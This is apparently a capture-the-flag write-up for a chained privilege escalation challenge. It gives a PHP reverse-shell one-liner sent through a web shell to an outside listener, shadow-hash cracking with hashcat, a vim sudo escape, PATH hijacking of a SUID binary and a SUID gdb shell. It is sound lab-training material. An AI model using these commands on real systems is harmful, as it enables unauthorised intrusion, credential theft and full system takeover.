# Name: Web: Privilege Escalation: Escalation

## Description

Can you climb to the top?

## Vulnerability

This challenge chains several privilege escalation techniques:

- An unauthenticated web shell in the application provides remote command execution as the `www` user.
- A readable `/opt/.../shadow.bak` file exposes password hashes that can be cracked to obtain the `user2` password.
- A `sudo` rule allows `user2` to run `vim` as `user3`, which can be abused with a GTFOBins payload.
- A SUID binary calls `chmod` using a relative path, making it vulnerable to `PATH` hijacking.
- A SUID `gdb` binary can be used to spawn a privileged shell and read the final flag.

## Exploit

### 1. Reverse shell from web to a proper shell

Using the following payload on the webshell we can easily get a reverse shell on our VPS/ngrok:

```php
php -r '$sock=fsockopen("IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3")';
```

![img1](./sol/support/1.png)

### 2. Privilege escalation: www to user2

We receive the following hint:
![img2](./sol/support/2.png)

#### 2.1

As it was suggested there are hashes hidden, `shadow.bak` is a pretty common place where they can be found:

```bash
find / -name 'shadow.bak' 2>/dev/null
```

![img3](./sol/support/3.png)

#### 2.2

Also the hint suggested to filter our password wordlist to crack it faster:

```bash
cat /path/to/rockyou.txt | grep "cherry" > rockyou_cherry_filter.txt
```

![img4](./sol/support/4.png)

#### 2.3

We crack it using hashcat:

```bash
hashcat -a 0 -m 1800 user2_hash rockyou_cherry_filter.txt
```

![img5](./sol/support/5.png)
And obtain password `!!cherry!!`
![img6](./sol/support/6.png)

#### 2.4

Now you can login as user2 and get the first flag:
![img7](./sol/support/7.png)

### 3. Privilege escalation: user2 to user3

#### 3.1

If we check `sudo -l` we will get the following result:
![img8](./sol/support/8.png)

#### 3.2

First [payload](https://gtfobins.github.io/gtfobins/vim/) from GTFOBins does the trick:

```bash
sudo -u user3 /usr/bin/vim -c ':!/bin/bash'
```

![img9](./sol/support/9.png)

### 4. Privilege escalation: user3 to user4

#### 4.1

Checking for suid binaries and we find a weird one:

```bash
find / -perm -u=s -type f 2>/dev/null
```

![img10](./sol/support/10.png)

#### 4.2

If we reverse it we can see that is a simple C code that will set our uid/gid to `user4` and execute `chmod` with the **relative path**. This is vulnerable to `path hijacking`:

```bash
ltrace /usr/bin/fixpermissions
```

![img11](./sol/support/11.png)

#### 4.3

We setup an isolated folder where we can craft our payload for `path hijacking attack`:

```bash
mkdir -p /tmp/test
cd /tmp/test
echo "/bin/bash -p" > chmod
chmod 777 chmod
export PATH=/tmp/test:$PATH
/usr/bin/fixpermissions
```

And eventually get the last flag:
![img12](./sol/support/12.png)

### 5. Privilege escalation: user4 to user5

#### 5.1

We need to do gdb `gdb hijack`:  
Check gdb permissions  
![img13](./sol/support/13.png)

Execute shell with gdb.

```bash
gdb -nx -ex 'python import os; os.execl("/bin/sh", "sh", "-p")' -ex quit
```

![img14](./sol/support/14.png)

Extract the flag!!
![img15](./sol/support/15.png)
